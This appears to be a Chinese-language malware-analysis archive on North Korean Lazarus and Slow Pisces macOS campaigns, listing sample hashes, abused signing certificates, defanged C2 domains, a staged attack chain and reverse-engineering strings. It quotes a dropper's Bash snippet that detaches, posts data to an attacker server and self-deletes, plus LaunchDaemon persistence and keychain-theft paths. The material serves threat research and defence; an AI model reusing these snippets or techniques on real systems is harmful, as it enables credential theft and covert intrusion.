# [APT] 朝鲜Lazarus与Slow Pisces跨代macOS行动（Dacls、WatchCat、GMERA、BotKing与RNStealer）

* **攻击类型**：国家级 APT 跨代多语言 macOS 定向渗透与供应链投毒（开源 2FA 工具与加密货币行情/交易客户端克隆、有效苹果开发者签名滥用、原生 SwiftUI 假系统密码框、AI 反深伪安全工具 Bash 投放器及 Rust `crates.io` 生态供应链植入）
* **活跃时间与地区**：长期跨代演进并持续活跃至 2026 年夏季（历史经典归档覆盖 `Dacls`、`WatchCat`、`GMERA`、`CoinTicker/EvilEgg`、`BotKing` 与 `RNStealer`；2026 年新波次包括 `2026-04-23` SwiftUI Telegram C2 载荷与 `2026-06-24` Deepfake Guard 投放器） · 全球加密货币行业从业者、交易平台人员、资产持有者及 Apple Silicon Web3/区块链开发者 · 实测归档覆盖 8 条独立家族/波次实样（具体总感染量与涉案金额未在既有归档中统一披露）
* **涉事软件与样本**：
  * **威胁组织**：朝鲜（DPRK）**Lazarus** 与 **Slow Pisces**
  * **核心家族与伪装载体**：
    * **Dacls（`TinkaOTP`）**：重打包开源两步验证器 `TinkaOTP.dmg`（`899e66ede95686a06394f707dd09b7c29af68f95d22136f0a023bfd01390ad53`，`6,462,928` 字节 zlib 压缩 UDIF DMG，解压 `15,009,792` 字节含自定义安装背景图及 Swift 运行时）；外层归档 `Dacls.zip`（`c4833f2df029efe1a93aa82860c1e927a613282455f58e363143fdda85ff2acd`，`6,708,413` 字节）另含界面资源伪装载荷 `Dacls/SubMenu.nib`（`846d8647d27a0d729df40b13a644f3bffdc95f6d0e600f2195c85628d59f1dc6`）
    * **OSX.WatchCat**：加密交易外壳后门 `WatchCat/WatchCat`（`3bb96bfaf492782b38985f4bd6b7e7f9dc22c1332b42bb74b16041298fd31f93`，实测 `66,848` 字节 `x86_64` Mach-O，Ad-Hoc 标识 `watchcat-55554944bdc1c0e9500333a1ae7998ec7158fe7d`；归档 `WatchCat.zip` `2919072fee2918e0a5267a933b1175b7afa303e1ca92f0d27a1c55b33b1db067`，`19,273` 字节）
    * **OSX.GMERA**：归档 `GMERA.zip`（`c08c30e956c20ba2c2b4f671344dcf5c45ff66c9b03d32fad58951bc543d86bd`，`21,123,036` 字节，含 7 项），内含两个有效签名的克隆交易终端：
      * `Licatrade`（`49feb795e6d9bce63ee445e581c4cf4a8297fbf7848b6026538298d708bed172`，`56,512` 字节 `x86_64` Swift/AppKit Mach-O）：`signing_id=com.trading.Licatrade.app`，证书 `Developer ID Application: Andrey Novoselov (M8WVDT659T)`，C2 `http://stepbystepby[.]com/link.php?`
      * `Cointrazer`（`138a54a0a1fe717cf0ffd63ef2a27d296456b5338aed8ef301ad0e90b0fe25ae`）：证书 `Developer ID Application: Andrei Sobolev (A265HSB92F)`，C2 `http://nagsrsdfsudinasa[.]com/link.php?`
      * 同套件/同族关联：`run.sh`、`nytyntrun.sh`、`Trial_Stockfoli_1.zip`、`Trial_Stockfoli_2.zip` 及同族报道的同形字标识 `com.appIe.Trezarusios.Trezarus`（大写 `I` 仿冒小写 `l`）
    * **CoinTicker / EvilEgg**：伪装行情工具 `CoinTicker.app`（`com.coins.CoinTicker`，`LSUIElement=True`，报道外层签名 `Developer ID Application: Andrej Sevostopol (49LJX6DH22)`，掩护接口 `api.bitfinex.com/v1/pubticker/`，伪苹果 C2 `appleservices[.]info/knock.php`，植入 EggShell / EvilOSX）；夹带仿系统库组件 `Contents/Frameworks/libswiftFoundation.dylib`（`4daba6f3c36ccadd4fee75a545d74c4d911361c918cf3462981a802439166fcb`，`2,844,560` 字节 `x86_64` Swift Mach-O dylib；归档 `EvilEgg.zip` `4dca70d5f8aa0a884f26f5d4ba74181c1fedff2e946251989ff2e4a257d7a60c`）
    * **BotKing**：Rust `crates.io` 供应链投毒关联载荷 `BotKing/t_rust_arm64`（`74d3447e7cf99c99ea01a16332ec27432dfb0f491e10e67cd118065a60483306`，`3,072,096` 字节 ARM64 Mach-O，Ad-Hoc `signing_id="t_rust_arm64"`；归档 `BotKing.zip` `4abd1fc21cdc6b162b4f4c8476201c4cfad22c11e3c29dad354703a64f710471`）
    * **RNStealer（Slow Pisces）**：轻量窃密套件 `RNStealer.zip`（`7f9c81421c34f1b8603e422f9ee78bcf48b1ddb91a6e702de1b759fb8e9a475d`，`4,149` 字节，含 `readme.txt`、`RN Loader`、`RN Stealer`、`YAML Deserialization Payload`）
    * **2026-04 Lazarus SwiftUI Telegram C2 载荷**：ARM64 Swift 5 Mach-O（`da4c156e240ba254f2a88ecd980cc5c1410814745ac08ddc68abb2d19eff277c`，`2,163,360` 字节，Ad-Hoc `TeamApp_vmp-55554944ef5067a25e9334268602c5416f4e4f09`，C2 `https://api[.]telegram[.]org/bot`）
    * **2026-06 Lazarus Deepfake Guard Bash 投放器**：`check_bot_m`（`d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45`，`28,148` 字节明文 Bash，内含 `/var/tmp/deepfake_guard_work` / `deepfake_guard_run.sh`，C2 `https://deep-ai-detect[.]xyz/guard-launcher-result` 与 `/guard-install-log`）
  * **本地样本总库路径（本案核心挂载样本）**：
    * `BotKing`：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/BotKing_74d3447e7cf9_BotKing.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/BotKing_74d3447e7cf99c99.bin`（SHA-256 `74d3447e7cf99c99ea01a16332ec27432dfb0f491e10e67cd118065a60483306`）
    * `CoinTicker-EvilEgg-DPRK`：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/CoinTicker-EvilEgg-DPRK_4daba6f3c36c_EvilEgg.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/CoinTicker-EvilEgg-DPRK_4daba6f3c36ccadd.dylib`（SHA-256 `4daba6f3c36ccadd4fee75a545d74c4d911361c918cf3462981a802439166fcb`）
    * `Dacls`（`TinkaOTP.dmg`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/Dacls_899e66ede956_Dacls.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/Dacls_899e66ede95686a0.dmg`（SHA-256 `899e66ede95686a06394f707dd09b7c29af68f95d22136f0a023bfd01390ad53`）
    * `OSX.GMERA`（`Licatrade`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/OSX.GMERA_49feb795e6d9_GMERA.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/OSX.GMERA_49feb795e6d9bce6.bin`（SHA-256 `49feb795e6d9bce63ee445e581c4cf4a8297fbf7848b6026538298d708bed172`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：加密行业工具仿冒、AI 反深伪诱饵与 Rust 开源供应链切入

* **行为序列与强迫交互**：
  1. **加密交易与 2FA 工具仿冒投递（`Dacls` / `WatchCat` / `GMERA` / `CoinTicker`）**：Lazarus 面向加密货币从业者与交易员投放克隆桌面客户端或实用小工具，包括开源两步验证器重打包版本 `TinkaOTP.dmg`（内藏 `Dacls` 载荷）、加密看盘应用 `CoinTicker.app`、克隆交易端 `Licatrade` / `Cointrazer`（随包附 `Trial_Stockfoli_1.zip` / `Trial_Stockfoli_2.zip`）以及 `WatchCat`。
  2. **2026 前沿社工与 AI 反深伪诱饵（`Deepfake Guard` / SwiftUI 载荷）**：2026 年 4–6 月新波次紧跟招聘与视频会议防诈热点，分别以假招聘/Web3 会议应用投递原生 SwiftUI 载荷（`da4c156e`），以及以“AI 深度伪造防护工具（`deepfake_guard` / `check_bot_m`）”名义诱骗会议参与者运行 28 KB Bash 安装脚本（`d48114cf`）。
  3. **开源生态构建期投毒（`BotKing` / `RNStealer`）**：`BotKing` 通过与公开追踪 `arrayref` 事件同源的 Rust `crates.io` 供应链投毒进入 Apple Silicon Web3 开发者工程依赖树，在 `cargo build` 构建期间静默落地 `t_rust_arm64`；`RNStealer` 则以 `readme.txt`、`RN Loader`、`RN Stealer` 与 `YAML Deserialization Payload` 四件套诱导按说明执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段外部钓鱼邮件或招聘对话逐字原话（各载体通过仿冒品牌名称 `TinkaOTP`、`CoinTicker`、`Licatrade`、`Cointrazer` 与安全工具名 `check_bot_m` / `deepfake_guard` 实施信任诱导）。

#### 阶段 2：有效 Developer ID 签名绕过 Gatekeeper 与系统马甲隐身

* **行为序列与强迫交互**：
  1. **购买/盗用有效苹果开发者签名**：`GMERA` 中的 `Licatrade`（`Andrey Novoselov (M8WVDT659T)`）与 `Cointrazer`（`Andrei Sobolev (A265HSB92F)`）以及报道记录中的 `CoinTicker.app`（`Andrej Sevostopol (49LJX6DH22)`）均持有有效 Apple Developer ID 签名，使应用双击运行可跳过未签名拦截。
  2. **标识仿冒、资源藏匿与后台分离**：
     * `GMERA` 同族记录中在 CodeDirectory 构造大写 `I` 冒充小写 `l` 的同形字标识 `com.appIe.Trezarusios.Trezarus`，且设置 `LSUIElement=true` 在 Dock 栏隐身；`CoinTicker.app` 同样启用 `LSUIElement=True` 并将恶意组件命名为系统 Swift 库 `libswiftFoundation.dylib` 混入 `Contents/Frameworks/`；
     * `Dacls` 将核心后门隐藏于界面布局资源文件名 `SubMenu.nib` 中；
     * `check_bot_m` 则通过设置 `NVDG_DETACHED=1` 与 `nohup bash "$0" "$@" >/dev/null 2>&1 &` 实现无窗口后台自我分离。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段弹窗文案。

#### 阶段 3：正常业务掩护或原生 SwiftUI 假密码窗强迫交互

* **行为序列与强迫交互**：
  1. **真功能掩护并行潜伏**：`TinkaOTP` 挂载带有自定义背景图的 DMG 拖拽安装窗并在安装后保留正常 2FA 验证码生成功能；`CoinTicker` 在顶部状态栏实时调用 `api.bitfinex.com/v1/pubticker/` 展示币价行情；`GMERA` 展示交易客户端界面维持可信外观，从而大幅降低目标警觉。
  2. **原生 SwiftUI 假系统密码框（`da4c156e`）与系统授权诱导**：2026-04 实样摒弃易被监控的 `osascript` 外部进程弹窗，在单进程内直接链接 `SwiftUI.framework`、`NSSecureTextField`、系统 SF Symbols（`Image(systemName:)`）与 `_CFUserNotificationDisplayAlert`，渲染高仿 macOS 系统授权密码窗，内置 `_password`、`_isPasswordFocused`、`_isPasswordDisabled`、`_passwordAttempts` 与 `correctPassword` 校验状态诱导用户输入登录口令（`GMERA` 家族档案亦记载存在假密码弹窗 `PWD_DIALOG` 与辅助功能/录屏 `TCC` 授权诱导）。
* **真实诱骗原话 / 界面文案**：

> **【2026-04 Lazarus 原生 SwiftUI 假密码弹窗原话（`da4c156e` 二进制字符串直出）】**
> * `"Enter your password to allow this."`（请输入您的密码以允许此操作。）
>
> **【同族 GMERA 假系统更新/验证密码框转述话术（GMERA 家族档案记录）】**
> * 原生 `NSAlert` / AppleScript 对话框标题仿冒系统更新或安全验证，文案大意为要求输入 macOS 登录密码以完成安全更新并继续使用交易功能，按钮为「好/取消」（静态二进制未直出明文）。

#### 阶段 4：持久化驻留、反取证擦除与多通道窃密外传

* **行为序列与强迫交互**：
  1. **系统持久化与多模块加载**：`WatchCat` 写入 `/Library/LaunchDaemons/%s` 并调用 `launchctl load %s > /dev/null 2>&1 &` 驻留，通过 `_popen` 与 `libcurl` 执行远控指令；`CoinTicker/EvilEgg` 回连 `appleservices[.]info/knock.php` 下载 EggShell / EvilOSX 并配置 `LaunchAgents`；`Dacls` 采用插件式模块化远控框架下发文件窃取与命令执行能力。
  2. **C2 外传与本地窃密**：
     * `da4c156e` 将骗得的系统口令经 `JSONObjectWithData` 封装，直接 POST 至 `https://api[.]telegram[.]org/bot`；
     * `GMERA`（`Licatrade`/`Cointrazer`）通过 `_OBJC_CLASS_$_NSTask` 与大小写变异路径 `/bin/basH` 执行指令，分别外连 `stepbystepby[.]com/link.php?` 与 `nagsrsdfsudinasa[.]com/link.php?`；
     * `RNStealer` 定向定位拷贝 `os.path.join(home_dir, 'Library', 'Keychains', 'login.keychain-db')` 钥匙串及浏览器钱包数据；`BotKing` 采集系统指纹（`sysctlbyname`）并经 `posix_spawnp` 派生受控子进程。
  3. **遥测上报与 60 秒自毁清理（`check_bot_m`）**：`check_bot_m` 附带 HTTP 头 `X-Guard-Platform: macos` 向 `https://deep-ai-detect[.]xyz/guard-launcher-result` 与 `/guard-install-log` 上传结果，解码 `$_37b4ae` 释放 `/var/tmp/deepfake_guard_work`（`deepfake_guard_run.sh`）至 `/var/tmp/.kdm.XXXXXX` 并 `chmod 700` 执行，最后在后台启动 60 秒循环强制删除 `/var/tmp/upda_m`、`upda_w`、脚本自身 `${0}`、`/var/tmp/.kdm.*` 及 `.launcher.status` 状态文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段涉诈界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **2026-04 原生 SwiftUI + Telegram Bot C2 符号实证（`da4c156e`，`2,163,360` 字节 ARM64 Mach-O）**：
  * 链接框架与关键符号：`/System/Library/Frameworks/SwiftUI.framework/Versions/A/SwiftUI`、`libswiftCore.dylib`、`_OBJC_CLASS_$_NSSecureTextField`、`_$s7SwiftUI5ImageV10systemNameACSS_tcfC`、`_CFUserNotificationDisplayAlert`、`_$s10Foundation10URLRequestV10httpMethodSSSgvs`、`_dlopen`。
  * 二进制明文状态变量与弹窗串：`_password`、`_isPasswordFocused`、`_isPasswordDisabled`、`_passwordAttempts`、`correctPassword`、`"Enter your password to allow this."`、`https://api[.]telegram[.]org/bot`。
* **2026-06 Deepfake Guard 自毁投放器代码片段（`d48114cf`，`28,148` 字节 Bash）**：
  ```bash
  LAUNCHER_RESULT_URL="https://deep-ai-detect[.]xyz/guard-launcher-result"
  # 后台分离与遥测上报
  NVDG_DETACHED=1 nohup bash "$0" "$@" >/dev/null 2>&1 &
  curl -sk -X POST -H "Content-Type: application/json" -H "X-Guard-Platform: macos" -d '{"ok":...,"platform":"macos"}' "$LAUNCHER_RESULT_URL"
  # 内层解码关键字段：GUARD_DIR="/var/tmp/deepfake_guard_work" / deepfake_guard_run.sh
  mktemp /var/tmp/.kdm.XXXXXX && chmod 700 ...
  # 60 秒后台循环自毁清理
  while [ "$n" -lt 60 ]; do rm -f /var/tmp/upda_m /var/tmp/upda_w ... "${0}" /var/tmp/.kdm.* ...; sleep 1; done &
  ```
* **`WatchCat`（`3bb96bfa`）与 `GMERA`（`49feb795`）Mach-O 逆向锚点**：
  * `WatchCat`（`66,848` 字节 x86_64）：导入 `_popen`、`_curl_easy_init`、`_curl_easy_setopt`、`_curl_easy_perform`、`_curl_easy_cleanup`；携带 Entitlements `com.apple.security.get-task-allow`、`com.apple.security.temporary-exception.files.absolute-path.read-only`、`com.apple.security.temporary-exception.mach-lookup.global-name`；明文含 `launchctl load %s > /dev/null 2>&1 &`、`/Library/LaunchDaemons/%s`、`_InsertToLaunchDaemons`、`sw_vers -productName` 及 `Mac OS X 10_13_6 / Safari 605.1.15` 伪装 UA。
  * `GMERA/Licatrade`（`56,512` 字节 x86_64）：`signing_id=com.trading.Licatrade.app`、`Developer ID Application: Andrey Novoselov (M8WVDT659T)`，导入 `_OBJC_CLASS_$_NSTask`，含大小写变异路径 `/bin/basH` 与 C2 `http://stepbystepby[.]com/link.php?`；同包 `Cointrazer` 签名为 `Andrei Sobolev (A265HSB92F)`，C2 为 `http://nagsrsdfsudinasa[.]com/link.php?`。
* **`BotKing`（`74d3447e`）与 `CoinTicker/EvilEgg`（`4daba6f3`）符号对抗锚点**：
  * `BotKing/t_rust_arm64`（`3,072,096` 字节 ARM64）：导入 `_sysctlbyname` 与 `_posix_spawnp` / `_posix_spawn_file_actions_*` / `_posix_spawnattr_*` 系列进程控制原语；去除明文 C2（`urls=[]`），仅留通用 Rust `getrandom`、TLS 握手枚举与根证书字符串混杂于正常编译上下文中。
  * `EvilEgg/libswiftFoundation.dylib`（`2,844,560` 字节 x86_64，`11,397` 符号）：借系统运行时库同名掩护，导入 `__T010Foundation17URLResourceValuesV17isSystemImmutableSbSgvg`、`__T010Foundation17URLResourceValuesV22volumeIsRootFileSystemSbSgvg`、`URLByResolvingAliasFileAtURL:options:error:` 及 `dataWithJSONObject:options:error:`、`password` 选择器。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立新增网页全文（本档案依据原旧档案及本地 Objective-See / MalwareBazaar 归档样本静态逆向整理；`Dacls/readme.txt` 引用 `https://objective-see[.]com/blog/blog_0x57.html`，`BotKing/readme.txt` 引用 Wiz 关于 `arrayref` Rust 供应链攻击公开追踪）
* **真实下载样本**：
  * `BotKing`（`t_rust_arm64`）| SHA-256：`74d3447e7cf99c99ea01a16332ec27432dfb0f491e10e67cd118065a60483306` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/BotKing_74d3447e7cf9_BotKing.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/BotKing_74d3447e7cf99c99.bin`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/74d3447e7cf99c99/inner_extracted/74d3447e_t_rust_arm64`）
  * `CoinTicker-EvilEgg-DPRK`（`libswiftFoundation.dylib`）| SHA-256：`4daba6f3c36ccadd4fee75a545d74c4d911361c918cf3462981a802439166fcb` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/CoinTicker-EvilEgg-DPRK_4daba6f3c36c_EvilEgg.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/CoinTicker-EvilEgg-DPRK_4daba6f3c36ccadd.dylib`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/4daba6f3c36ccadd/libswiftFoundation.dylib`）
  * `Dacls`（`TinkaOTP.dmg` / `SubMenu.nib`）| 主归档内层 `TinkaOTP.dmg` SHA-256：`899e66ede95686a06394f707dd09b7c29af68f95d22136f0a023bfd01390ad53`（`SubMenu.nib` SHA-256：`846d8647d27a0d729df40b13a644f3bffdc95f6d0e600f2195c85628d59f1dc6`）| 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/Dacls_899e66ede956_Dacls.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/Dacls_899e66ede95686a0.dmg`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/846d8647d27a0d72/inner_extracted/899e66ed_TinkaOTP.dmg`）
  * `OSX.GMERA`（`Licatrade`）| SHA-256：`49feb795e6d9bce63ee445e581c4cf4a8297fbf7848b6026538298d708bed172` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/OSX.GMERA_49feb795e6d9_GMERA.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/OSX.GMERA_49feb795e6d9bce6.bin`（另存解包实体：`诱骗类调研wiki/corpus/samples/unpacked/49feb795e6d9bce6/inner_extracted/49feb795_Licatrade`）
  * 关联本地在野样本：`WatchCat`（`3bb96bfaf492782b38985f4bd6b7e7f9dc22c1332b42bb74b16041298fd31f93`）、`RNStealer`（`7f9c81421c34f1b8603e422f9ee78bcf48b1ddb91a6e702de1b759fb8e9a475d`）、`Lazarus-SwiftUI-Telegram-MachO`（`da4c156e240ba254f2a88ecd980cc5c1410814745ac08ddc68abb2d19eff277c`）、`Lazarus-DeepfakeGuard-macOS-SH`（`d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45`）
